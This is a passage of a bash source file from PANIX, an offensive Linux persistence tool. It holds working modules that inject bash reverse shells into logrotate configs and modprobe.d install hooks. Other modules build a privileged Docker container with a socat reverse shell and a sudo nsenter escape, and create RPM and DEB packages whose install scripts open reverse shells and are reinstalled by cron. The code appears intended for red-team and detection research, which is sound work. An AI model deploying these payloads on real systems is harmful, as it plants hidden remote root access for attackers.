				echo "sudo ./panix.sh --logrotate --default --ip 10.10.10.10 --port 1337 --config /etc/logrotate.d/rsyslog"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --logrotate --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_logrotate
				exit 0
				;;
			* )
				echo "Invalid option for --logrotate: $1"
				echo "Try './panix.sh --logrotate --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "Logrotate configs in /etc/logrotate.d/ are owned by root."
		exit 1
	fi

	# Check logrotate is installed
	if ! command -v logrotate &>/dev/null; then
		echo "Error: logrotate is not installed or not in PATH."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --logrotate --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --logrotate --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --logrotate --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --logrotate --help' for more information."
		exit 1
	fi

	# ================================================================
	# Auto-detect a suitable logrotate config
	# ================================================================
	# Pick a config that already has a postrotate block — we inject
	# into it so it looks natural. Configs that rotate frequently
	# and are present on most systems are preferred.

	if [[ -z "$target_conf" ]]; then
		# Scan /etc/logrotate.d/ — prefer configs with an existing postrotate block
		if [[ -d /etc/logrotate.d ]]; then
			for conf in /etc/logrotate.d/*; do
				if [[ -f "$conf" ]] && grep -q "postrotate" "$conf" 2>/dev/null; then
					target_conf="$conf"
					break
				fi
			done
		fi

		# Fallback: pick any config in the directory
		if [[ -z "$target_conf" && -d /etc/logrotate.d ]]; then
			for conf in /etc/logrotate.d/*; do
				if [[ -f "$conf" ]]; then
					target_conf="$conf"
					break
				fi
			done
		fi

		if [[ -z "$target_conf" ]]; then
			echo "[-] Error: Could not find a suitable logrotate config in /etc/logrotate.d/."
			echo "    Specify one with --config <path>."
			exit 1
		fi

		echo "[*] Auto-detected logrotate config: $target_conf"
	else
		if [[ ! -f "$target_conf" ]]; then
			echo "[-] Warning: '$target_conf' does not exist."
			echo "    It will be created, but logrotate may not process it without"
			echo "    a matching log file path."
		fi
		echo "[*] Target logrotate config: $target_conf"
	fi

	# ================================================================
	# Inject into the logrotate config
	# ================================================================
	# Strategy:
	#   - If the config already has a postrotate block, inject the
	#     payload line right after "postrotate" (before existing cmds).
	#   - If no postrotate block exists, add one before the closing "}"
	#     of the first stanza.
	#
	# Backup the original file first.

	if [[ -f "$target_conf" ]] && ! grep -q "# PANIX" "$target_conf" 2>/dev/null; then
		cp "$target_conf" "${target_conf}.panix.bak"
		echo "[*] Backed up original config to: ${target_conf}.panix.bak"
	fi

	if grep -q "postrotate" "$target_conf" 2>/dev/null; then
		# Inject after the "postrotate" line
		sed -i "/postrotate/a\\
\\t\\t${payload} # PANIX" "$target_conf"
		echo "[+] Injected payload into existing postrotate block."
	else
		# No postrotate block — add one before the last closing "}"
		# Find the last "}" and insert a postrotate block before it
		local last_brace_line
		last_brace_line=$(grep -n "^}" "$target_conf" | tail -1 | cut -d: -f1)

		if [[ -n "$last_brace_line" ]]; then
			sed -i "${last_brace_line}i\\
\\tpostrotate\\
\\t\\t${payload} # PANIX\\
\\tendscript" "$target_conf"
			echo "[+] Added postrotate block with payload."
		else
			echo "[-] Error: Could not find a closing '}' in $target_conf."
			echo "    The config file may have an unexpected format."
			exit 1
		fi
	fi

	echo "[+] Modified logrotate config: $target_conf"

	# ================================================================
	# Validate the config
	# ================================================================

	echo "[*] Validating logrotate configuration..."
	if logrotate -d "$target_conf" &>/dev/null; then
		echo "[+] Logrotate config validation passed."
	else
		echo "[!] Warning: logrotate -d reported issues (may be non-fatal)."
		echo "[!] Check with: logrotate -d $target_conf"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Logrotate persistence established!"
	echo "[*] Config:  $target_conf"
	echo "[*] Payload fires via postrotate every time logs are rotated."
	echo "[*] Logrotate runs daily via systemd (logrotate.timer) or cron."
	echo "[*] To trigger immediately: sudo logrotate -f /etc/logrotate.conf"
}

# Revert Module: revert_logrotate.sh
revert_logrotate() {
	usage_revert_logrotate() {
		echo "Usage: ./panix.sh --revert logrotate"
		echo "Reverts any changes made by the setup_logrotate module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Scan all logrotate configs for PANIX artifacts
	# ================================================================
	# Check /etc/logrotate.d/ and /etc/logrotate.conf for injected lines.

	local configs_to_scan=(
		/etc/logrotate.conf
	)

	# Add all files in /etc/logrotate.d/
	if [[ -d /etc/logrotate.d ]]; then
		for conf in /etc/logrotate.d/*; do
			if [[ -f "$conf" ]]; then
				configs_to_scan+=("$conf")
			fi
		done
	fi

	for conf in "${configs_to_scan[@]}"; do
		if [[ -f "$conf" ]] && grep -q "# PANIX" "$conf" 2>/dev/null; then
			# Check if a backup exists — restore it (cleanest revert)
			if [[ -f "${conf}.panix.bak" ]]; then
				mv "${conf}.panix.bak" "$conf"
				echo "[+] Restored logrotate config from backup: $conf"
			else
				# No backup — remove the injected PANIX lines
				# Remove lines containing "# PANIX"
				sed -i '/# PANIX/d' "$conf"

				# If we added a whole postrotate block (postrotate + payload + endscript),
				# check if there's now an empty postrotate/endscript pair and remove it
				if grep -qP '^\s*postrotate\s*$' "$conf" 2>/dev/null; then
					# Check if the postrotate block is now empty
					local in_postrotate=0
					local is_empty=1
					while IFS= read -r line; do
						if echo "$line" | grep -qP '^\s*postrotate\s*$'; then
							in_postrotate=1
							continue
						fi
						if [[ $in_postrotate -eq 1 ]]; then
							if echo "$line" | grep -qP '^\s*endscript\s*$'; then
								break
							fi
							# Check if there's any non-whitespace content
							if echo "$line" | grep -qP '\S'; then
								is_empty=0
								break
							fi
						fi
					done < "$conf"

					if [[ $is_empty -eq 1 ]]; then
						# Remove the empty postrotate/endscript block
						sed -i '/^\s*postrotate\s*$/,/^\s*endscript\s*$/d' "$conf"
						echo "[+] Removed empty postrotate block from: $conf"
					fi
				fi

				echo "[+] Removed PANIX lines from: $conf"
			fi
			found=1
		fi

		# Clean up orphaned backup files
		if [[ -f "${conf}.panix.bak" ]]; then
			rm -f "${conf}.panix.bak"
			echo "[+] Removed orphaned backup: ${conf}.panix.bak"
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX logrotate persistence artifacts found."
	else
		echo "[+] Logrotate persistence reverted."
	fi

	return 0
}

# Module: setup_malicious_docker_container.sh
setup_malicious_docker_container() {
	local ip=""
	local port=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_malicious_docker_container() {
		echo "Usage: ./panix.sh --malicious-container [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--ip <ip>                    Specify IP address"
		echo "--port <port>                Specify port number"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--help|-h)
				usage_malicious_docker_container
				exit 0
				;;
			--examples )
				echo "Examples:"
				echo "./panix.sh --malicious-container --default --ip 10.10.10.10 --port 1337"
				exit 0
				;;
			* )
				echo "Invalid option for --malicious-container: $1"
				echo "Try './panix.sh --malicious-container --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port ]]; then
		echo "Error: --ip and --port must be specified."
		echo "Try './panix.sh --malicious-container --help' for more information."
		exit 1
	fi

	if ! docker ps &> /dev/null; then
		echo "Error: Docker daemon is not running or permission denied."
		exit 1
	fi

	# Dockerfile setup and Docker image creation
	DOCKERFILE="/tmp/Dockerfile"
	cat <<-EOF > $DOCKERFILE
	FROM alpine:latest

	RUN apk add --no-cache bash socat sudo util-linux procps

	RUN adduser -D lowprivuser

	RUN echo '#!/bin/bash' > /usr/local/bin/entrypoint.sh \\
		&& echo 'while true; do /bin/bash -c "socat exec:\"/bin/bash\",pty,stderr,setsid,sigint,sane tcp:$ip:$port"; sleep 60; done' >> /usr/local/bin/entrypoint.sh \\
		&& chmod +x /usr/local/bin/entrypoint.sh

	RUN echo '#!/bin/bash' > /usr/local/bin/escape.sh \\
		&& echo 'sudo nsenter -t 1 -m -u -i -n -p -- su -' >> /usr/local/bin/escape.sh \\
		&& chmod +x /usr/local/bin/escape.sh \\
		&& echo 'lowprivuser ALL=(ALL) NOPASSWD: /usr/bin/nsenter' >> /etc/sudoers

	USER lowprivuser

	ENTRYPOINT ["/usr/local/bin/entrypoint.sh"]
	EOF

	# Building and running the Docker container
	docker build -t malicious-container -f $DOCKERFILE . && \
	docker run -d --name malicious-container --privileged --pid=host malicious-container

	echo "[+] Malicious Docker container created and running."
	echo "[+] Reverse shell is executed every minute."
	echo "[+] To escape the container with root privileges, run '/usr/local/bin/escape.sh'."
	echo "[+] Docker container persistence established!" 
}

# Revert Module: revert_malicious_docker_container.sh
revert_malicious_container() {
	usage_revert_malicious_container() {
		echo "Usage: ./panix.sh --revert malicious-container"
		echo "Reverts any changes made by the setup_malicious_docker_container module."
	}

	# Check if Docker is available
	if ! docker ps &> /dev/null; then
		echo "Error: Docker daemon is not running or permission denied."
		return 1
	fi

	# Stop and remove the malicious container
	if docker ps -a --format '{{.Names}}' | grep -q '^malicious-container$'; then
		echo "[+] Stopping and removing the 'malicious-container'..."
		docker stop malicious-container >/dev/null 2>&1
		docker rm malicious-container >/dev/null 2>&1
		echo "[+] Container 'malicious-container' stopped and removed."
	else
		echo "[-] Container 'malicious-container' not found. No action needed."
	fi

	# Remove the Docker image
	if docker images -q malicious-container > /dev/null 2>&1; then
		echo "[+] Removing Docker image 'malicious-container'..."
		docker rmi malicious-container -f >/dev/null 2>&1
		echo "[+] Docker image 'malicious-container' removed."
	else
		echo "[-] Docker image 'malicious-container' not found. No action needed."
	fi

	# Remove the Dockerfile
	DOCKERFILE="/tmp/Dockerfile"
	if [[ -f "$DOCKERFILE" ]]; then
		echo "[+] Removing Dockerfile at $DOCKERFILE..."
		rm -f "$DOCKERFILE"
		echo "[+] Dockerfile removed."
	else
		echo "[-] Dockerfile at $DOCKERFILE not found. No action needed."
	fi

	return 0
}

# Module: setup_malicious_package.sh
setup_malicious_package() {
	local ip=""
	local port=""
	local mechanism=""
	local os_version=""
	local architecture=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_malicious_package() {
		echo "Usage: ./setup.sh --malicious-package [OPTIONS]"
		echo "--examples            Display command examples"
		echo "--ip <ip>             Specify IP address"
		echo "--port <port>         Specify port number"
		echo "--rpm                 Use RPM package manager"
		echo "--dpkg                Use DPKG package manager"
		echo "--help|-h             Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--rpm )
				mechanism="$1"
				;;
			--dpkg )
				mechanism="$1"
				;;
			--examples )
				echo "Example:"
				echo "sudo ./panix.sh --malicious-package --ip 10.10.10.10 --port 1337 --rpm | --dpkg"
				exit 0
				;;
			--help | -h )
				usage_malicious_package
				exit 0
				;;
			* )
				echo "Invalid option: $1"
				echo "Try './setup.sh --malicious-package --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port || -z $mechanism ]]; then
		echo "Error: --ip, --port, and one of --rpm or --dpkg must be specified."
		echo "Try './setup.sh --malicious-package --help' for more information."
		exit 1
	fi

	case $mechanism in
		--rpm )
			if ! command -v rpm &> /dev/null; then
					echo "Warning: RPM does not seem to be available. It might not work."
					return 1
			fi

			if ! command -v rpmbuild &> /dev/null; then
					echo "Error: rpmbuild is not installed."
					exit 1
			fi

			# Ensure the directory structure exists
			mkdir -p ~/rpmbuild/SPECS
			mkdir -p ~/rpmbuild/BUILD
			mkdir -p ~/rpmbuild/RPMS
			mkdir -p ~/rpmbuild/SOURCES
			mkdir -p ~/rpmbuild/SRPMS

			# RPM package setup
			PACKAGE_NAME="panix"
			PACKAGE_VERSION="1.0"
			cat <<-EOF > ~/rpmbuild/SPECS/${PACKAGE_NAME}.spec
			Name: ${PACKAGE_NAME}
			Version: ${PACKAGE_VERSION}
			Release: 1%{?dist}
			Summary: RPM package with payload script
			License: MIT

			%description
			RPM package with a payload script that executes a reverse shell.

			%prep
			# No need to perform any preparation actions

			%install
			# Create directories
			mkdir -p %{buildroot}/usr/bin

			%files
			# No need to specify any files here since the payload is embedded

			%post
			# Trigger payload after installation
			nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' &

			%clean
			rm -rf %{buildroot}

			%changelog
			* $(date +'%a %b %d %Y') John Doe <john.doe@example.com> 1.0-1
			- Initial package creation
			EOF
			# Build RPM package
			rpmbuild -bb ~/rpmbuild/SPECS/${PACKAGE_NAME}.spec

			# Install RPM package with forced overwrite
			VER=$(grep VERSION_ID /etc/os-release | cut -d '"' -f 2 | cut -d '.' -f 1)
			rpm -i --force ~/rpmbuild/RPMS/x86_64/${PACKAGE_NAME}-1.0-1.el${VER}.x86_64.rpm
			mv ~/rpmbuild/RPMS/x86_64/${PACKAGE_NAME}-1.0-1.el${VER}.x86_64.rpm /var/lib/rpm/${PACKAGE_NAME}.rpm
			rm -rf /root/rpmbuild
			# Add crontab entry for the current user
			echo "*/1 * * * * rpm -i --force /var/lib/rpm/${PACKAGE_NAME}.rpm > /dev/null 2>&1" | crontab -
			;;

		--dpkg )

			if ! command -v dpkg &> /dev/null; then
				echo "Warning: DPKG does not seem to be available. It might not work."
			fi

			# DPKG package setup
			PACKAGE_NAME="panix"
			PACKAGE_VERSION="1.0"
			DEB_DIR="${PACKAGE_NAME}/DEBIAN"
			PAYLOAD="#!/bin/sh\nnohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' &"

			# Create directory structure
			mkdir -p ${DEB_DIR}

			# Write postinst script
			echo -e "${PAYLOAD}" > ${DEB_DIR}/postinst
			chmod +x ${DEB_DIR}/postinst

			# Write control file
			echo "Package: ${PACKAGE_NAME}" > ${DEB_DIR}/control
			echo "Version: ${PACKAGE_VERSION}" >> ${DEB_DIR}/control
			echo "Architecture: all" >> ${DEB_DIR}/control
			echo "Maintainer: https://github.com/Aegrah/PANIX" >> ${DEB_DIR}/control
			echo "Description: This malicious package was added through PANIX" >> ${DEB_DIR}/control

			# Build the .deb package
			dpkg-deb --build ${PACKAGE_NAME}

			# Install the .deb package
			dpkg -i ${PACKAGE_NAME}.deb

			rm -rf ${PACKAGE_NAME}
			rm -rf ${DEB_DIR}

			# Add crontab entry for the current user
			echo "*/1 * * * * /var/lib/dpkg/info/${PACKAGE_NAME}.postinst configure > /dev/null 2>&1" | crontab -
			;;

		* )
			echo "Invalid mechanism specified."
			exit 1
			;;
	esac
	echo "[+] Malicious package persistence established."
}

# Revert Module: revert_malicious_package.sh
revert_malicious_package() {
	usage_revert_malicious_package() {
		echo "Usage: ./panix.sh --revert malicious-package"
		echo "Reverts any changes made by the setup_malicious_package module."
	}

	echo "[+] Reverting malicious package..."

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local mechanism=""
	local PACKAGE_NAME="panix"

	# Detect if RPM or DPKG was used
	if command -v rpm &> /dev/null && rpm -qa | grep -q "^${PACKAGE_NAME}"; then
		mechanism="rpm"
	elif command -v dpkg &> /dev/null && dpkg -l | grep -q "^ii  ${PACKAGE_NAME} "; then
		mechanism="dpkg"
	else
		echo "[-] Malicious package '${PACKAGE_NAME}' not found via RPM or DPKG. No action needed."
	fi

	if [[ "$mechanism" == "rpm" ]]; then
		echo "[+] Removing RPM package '${PACKAGE_NAME}'..."
		rpm -e --noscripts "${PACKAGE_NAME}"
		if [[ $? -eq 0 ]]; then
			echo "[+] RPM package '${PACKAGE_NAME}' removed successfully."
		else
			echo "[-] Failed to remove RPM package '${PACKAGE_NAME}'."
		fi

		# Remove the RPM file from /var/lib/rpm
		if [[ -f "/var/lib/rpm/${PACKAGE_NAME}.rpm" ]]; then
			echo "[+] Removing RPM file '/var/lib/rpm/${PACKAGE_NAME}.rpm'..."
			rm -f "/var/lib/rpm/${PACKAGE_NAME}.rpm"
			echo "[+] RPM file removed."
		else
			echo "[-] RPM file '/var/lib/rpm/${PACKAGE_NAME}.rpm' not found."
		fi

	elif [[ "$mechanism" == "dpkg" ]]; then
		echo "[+] Removing DPKG package '${PACKAGE_NAME}'..."
		dpkg --purge "${PACKAGE_NAME}"
		if [[ $? -eq 0 ]]; then
			echo "[+] DPKG package '${PACKAGE_NAME}' removed successfully."
		else
			echo "[-] Failed to remove DPKG package '${PACKAGE_NAME}'."
		fi
	fi

	# Remove the cron job added by the setup function
	echo "[+] Removing cron job associated with '${PACKAGE_NAME}'..."
	# Create a temporary file to store the current crontab
	crontab -l > /tmp/current_cron$$ 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "[-] No crontab for user $(whoami). No action needed."
		rm -f /tmp/current_cron$$
	else
		# Remove lines containing the malicious package commands
		grep -v ".*${PACKAGE_NAME}.*" /tmp/current_cron$$ > /tmp/new_cron$$
		# Install the new crontab
		crontab /tmp/new_cron$$
		echo "[+] Cron job removed."
		# Clean up temporary files
		rm -f /tmp/current_cron$$ /tmp/new_cron$$
	fi

	# Clean up any remaining build directories (RPM)
	if [[ -d "~/rpmbuild" ]]; then
		echo "[+] Removing RPM build directory '~/rpmbuild'..."
		rm -rf ~/rpmbuild
		echo "[+] RPM build directory removed."
	fi

	# Clean up any remaining package directories (DPKG)
	if [[ -d "${PACKAGE_NAME}" ]]; then
		echo "[+] Removing package directory '${PACKAGE_NAME}'..."
		rm -rf "${PACKAGE_NAME}"
		echo "[+] Package directory removed."
	fi

	# Remove any lingering files in /var/lib/dpkg/info (DPKG)
	if [[ -d "/var/lib/dpkg/info" ]]; then
		echo "[+] Cleaning up '/var/lib/dpkg/info'..."
		rm -f "/var/lib/dpkg/info/${PACKAGE_NAME}."*
		echo "[+] Cleanup completed."
	fi

	# Remove any package files left in the home directory
	if [[ -f "~/${PACKAGE_NAME}.deb" || -f "~/${PACKAGE_NAME}.rpm" ]]; then
		echo "[+] Removing package files '~/${PACKAGE_NAME}.deb' and/or '~/${PACKAGE_NAME}.rpm'..."
		rm -f ~/${PACKAGE_NAME}.deb ~/${PACKAGE_NAME}.rpm
		echo "[+] Package files removed."
	fi

	return 0
}

# Module: setup_modprobe.sh
setup_modprobe() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_module=""

	# modprobe.d install hook persistence.
	#
	# Abuses modprobe's "install" directive to execute a payload whenever
	# a kernel module is loaded. The "install" command overrides modprobe's
	# default behavior: instead of simply inserting the module, it runs
	# the specified command (which loads the real module, then the payload).
	#
	# Key constraint: on modern systemd (255+), systemd-modules-load and
	# kmod dependency loading SKIP install directives. Only the modprobe
	# binary and udev's direct module probing honor them. Therefore we
	# must hook a module that udev loads directly (a hardware driver),
	# NOT a dependency module.
	#
	# The module auto-detects a hardware driver loaded by udev by
	# finding "top-level" modules in lsmod (modules that no other
	# module depends on). These are the ones udev probes directly.
	#
	# The install hook uses at(1) for proxy execution to escape udev's
	# worker cgroup (which gets killed after the worker exits).
	#
	# Root only: /etc/modprobe.d/ is owned by root.
	#
	# Cross-distro: works on all Linux systems with modprobe/udev.
	#
	# MITRE: T1547.006 (Boot or Logon Autostart Execution: Kernel Modules)

	usage_modprobe() {
		echo "Usage: ./panix.sh --modprobe [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --module <module>                  Target kernel module (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --module <module>                  Target kernel module (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--module )
				shift
				target_module="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --modprobe --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (specific module):"
				echo "sudo ./panix.sh --modprobe --default --ip 10.10.10.10 --port 1337 --module snd_ens1371"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --modprobe --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_modprobe
				exit 0
				;;
			* )
				echo "Invalid option for --modprobe: $1"
				echo "Try './panix.sh --modprobe --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "/etc/modprobe.d/ is owned by root."
		exit 1
	fi

	# Check modprobe is available
	if ! command -v modprobe &>/dev/null; then
		echo "Error: modprobe is not installed or not in PATH."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --modprobe --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --modprobe --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --modprobe --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --modprobe --help' for more information."
		exit 1
	fi

	# Helper: check if a module is builtin (returns 0 if builtin)
	is_builtin_module() {
		local mod="$1"
		local filename
		filename=$(modinfo -F filename "$mod" 2>/dev/null)
		[[ "$filename" == "(builtin)" ]] && return 0
		return 1
	}

	# ================================================================
	# Step 1: Auto-detect a suitable kernel module to hook
	# ================================================================
	# We need a TOP-LEVEL module — one that udev probes DIRECTLY, not
	# a dependency pulled in by another module.
	#
	# Why: kmod only processes install directives for directly-probed
	# modules. Dependencies are loaded via kmod_module_insert_module()
	# which skips install commands entirely.
	#
	# Detection strategy:
	#   1. Parse lsmod to find which modules are listed as dependencies
	#      (they appear in column 4+ of other modules' rows)
	#   2. Modules NOT in any dependency list are "top-level" — these
	#      are the ones udev probes directly for hardware
	#   3. Among top-level modules, prefer ones bound to a bus driver
	#      (confirmed hardware driver loaded by udev)

	if [[ -z "$target_module" ]]; then
		echo "[*] Detecting top-level hardware driver modules..."

		# Build set of all modules that appear as dependencies
		local dep_modules
		dep_modules=$(lsmod 2>/dev/null | awk 'NR>1 && NF>3 {
			for(i=4; i<=NF; i++) {
				n=split($i, a, ",")
				for(j=1; j<=n; j++) if (a[j] != "") print a[j]
			}
		}' | sort -u)

		# Find top-level modules (not in dependency set)
		local top_level_modules=()
		while IFS= read -r mod; do
			if ! echo "$dep_modules" | grep -qx "$mod"; then
				top_level_modules+=("$mod")
			fi
		done < <(lsmod 2>/dev/null | awk 'NR>1 {print $1}')

		if [[ ${#top_level_modules[@]} -eq 0 ]]; then
			echo "[-] Error: Could not find any top-level modules."
			echo "    Specify one with --module <module>."
			exit 1
		fi

		# Among top-level modules, find ones bound to a bus driver
		# (these are hardware drivers loaded by udev on boot)
		for mod in "${top_level_modules[@]}"; do
			for bus_drivers in /sys/bus/*/drivers; do
				# Driver names may use hyphens where module names use underscores
				local mod_hyphen="${mod//_/-}"
				if [[ -d "${bus_drivers}/${mod}" ]] || [[ -d "${bus_drivers}/${mod_hyphen}" ]]; then
					target_module="$mod"
					echo "[*] Found hardware driver: $mod (bound to $(basename $(dirname $bus_drivers)) bus)"
					break 2
				fi
			done
		done

		# Fallback: pick the first top-level module that isn't a known
		# non-udev module (crypto helpers, virtual subsystems, etc.)
		if [[ -z "$target_module" ]]; then
			local skip_patterns="^(crypto|algif|ghash|polyval|sha|aes|crc|cmac|ecb|cbc)"
			for mod in "${top_level_modules[@]}"; do
				if ! echo "$mod" | grep -qE "$skip_patterns"; then
					target_module="$mod"
					echo "[*] Selected top-level module: $mod"
					break
				fi
			done
		fi

		# Last resort: first top-level module
		if [[ -z "$target_module" ]]; then
			target_module="${top_level_modules[0]}"
		fi

		echo "[*] Auto-detected target module: $target_module"
	else
		# Validate the specified module
		if is_builtin_module "$target_module"; then
			echo "[-] Error: Module '$target_module' is BUILTIN."
			echo "    Builtin modules are never loaded via modprobe."
			echo "    Check loadable modules with: lsmod"
			exit 1
		fi

		# Warn if the module is a dependency (install hook won't fire via udev)
		local dep_check
		dep_check=$(lsmod 2>/dev/null | awk 'NR>1 && NF>3 {
			for(i=4; i<=NF; i++) {
				n=split($i, a, ",")
				for(j=1; j<=n; j++) if (a[j] != "") print a[j]
			}
		}' | sort -u)
		if echo "$dep_check" | grep -qx "$target_module"; then
			echo "[!] Warning: '$target_module' is loaded as a DEPENDENCY of another module."
			echo "[!] On modern systems, install directives do NOT fire for dependency loads."
			echo "[!] The hook will work for manual 'modprobe $target_module' calls but"
			echo "[!] may NOT fire automatically on boot."
			echo "[!] Prefer a top-level hardware driver module for reliable boot persistence."
		fi

		if ! modinfo "$target_module" &>/dev/null && ! lsmod 2>/dev/null | grep -q "^${target_module}[[:space:]]"; then
			echo "[!] Warning: Module '$target_module' not found."
		fi
		echo "[*] Target kernel module: $target_module"
	fi

	# ================================================================
	# Step 2: Create the payload script + hook
	# ================================================================
	# The install hook fires inside udev's worker cgroup. Background
	# processes there get killed when the worker exits. To survive:
	#   - Primary: use at(1) for proxy execution (runs under atd's cgroup)
	#   - Fallback: systemd-run --scope (own transient cgroup)
	#   - Last resort: raw setsid fork (may be killed)
	#
	# The payload itself waits for network since udev fires before
	# networking is up.

	local payload_dir="/usr/local/lib/.panix"
	local payload_script="${payload_dir}/.modprobe-payload"
	local hook_script="${payload_dir}/.modprobe-hook"

	mkdir -p "$payload_dir"

	# The payload script: waits for network, then executes
	cat > "$payload_script" << PAYLOAD_EOF
#!/bin/sh
# Wait for network (up to 120s)
i=0
while [ \$i -lt 60 ]; do
    ip route show default 2>/dev/null | grep -q . && break
    sleep 2
    i=\$((i + 1))
done
sleep 3
${payload} # PANIX
PAYLOAD_EOF

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# The hook script: called by modprobe's install directive.
	# Uses at(1) for proxy execution to escape udev's worker cgroup.
	cat > "$hook_script" << HOOK_EOF
#!/bin/sh
if command -v at >/dev/null 2>&1; then
    echo "${payload_script}" | at now 2>/dev/null
elif command -v systemd-run >/dev/null 2>&1; then
    systemd-run --quiet --no-block --scope ${payload_script} 2>/dev/null
else
    setsid ${payload_script} </dev/null >/dev/null 2>&1 &
fi
exit 0
HOOK_EOF

	chmod 0755 "$hook_script"
	echo "[+] Created hook script: $hook_script"

	# ================================================================
	# Step 3: Create the modprobe.d configuration
	# ================================================================

	local modprobe_conf="/etc/modprobe.d/panix.conf"

	if [[ -f "$modprobe_conf" ]] && ! grep -q "# PANIX" "$modprobe_conf" 2>/dev/null; then
		cp "$modprobe_conf" "${modprobe_conf}.panix.bak"
		echo "[*] Backed up existing config: ${modprobe_conf}.panix.bak"
	fi

	cat > "$modprobe_conf" << CONF_EOF
# System module configuration
# Ensures proper initialization sequence for ${target_module}
install ${target_module} /sbin/modprobe --ignore-install ${target_module} ; ${hook_script} # PANIX
CONF_EOF

	chmod 0644 "$modprobe_conf"
	echo "[+] Created modprobe config: $modprobe_conf"

	# ================================================================
	# Step 4: Validate
	# ================================================================

	echo "[*] Validating modprobe configuration..."
	local modprobe_output
	modprobe_output=$(modprobe --show-depends "$target_module" 2>&1)
	if [[ $? -eq 0 ]] || echo "$modprobe_output" | grep -q "install"; then
		echo "[+] Modprobe config validation passed."
	else
		echo "[!] Warning: modprobe --show-depends reported unexpected output."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] modprobe.d install hook persistence established!"
	echo "[*] Config:          $modprobe_conf"
	echo "[*] Hook script:     $hook_script"
	echo "[*] Payload script:  $payload_script"
	echo "[*] Target module:   $target_module"
	echo "[*] Proxy exec:      at(1) → atd cgroup (survives udev cleanup)"
	echo "[*] Fallback chain:  at(1) → systemd-run → setsid"
	echo ""
	echo "[*] How it works:"
	echo "    1. On boot, udev detects hardware and probes $target_module"
	echo "    2. kmod processes the install directive in /etc/modprobe.d/"
	echo "    3. Hook uses at(1) to proxy-execute payload under atd's cgroup"
	echo "    4. Payload waits for network, then runs"
	echo ""
	echo "[*] Also triggers on: sudo modprobe -r $target_module && sudo modprobe $target_module"
	echo ""
	echo "[*] Caveats:"
	echo "    - Only fires for directly-probed modules (not dependency loads)"
	echo "    - On systemd 255+, systemd-modules-load skips install directives"
	echo "    - The hook must be for a hardware driver that udev loads on boot"
}

# Revert Module: revert_modprobe.sh
revert_modprobe() {
	usage_revert_modprobe() {
		echo "Usage: ./panix.sh --revert modprobe"
		echo "Reverts any changes made by the setup_modprobe module."
	}

	if ! check_root; then
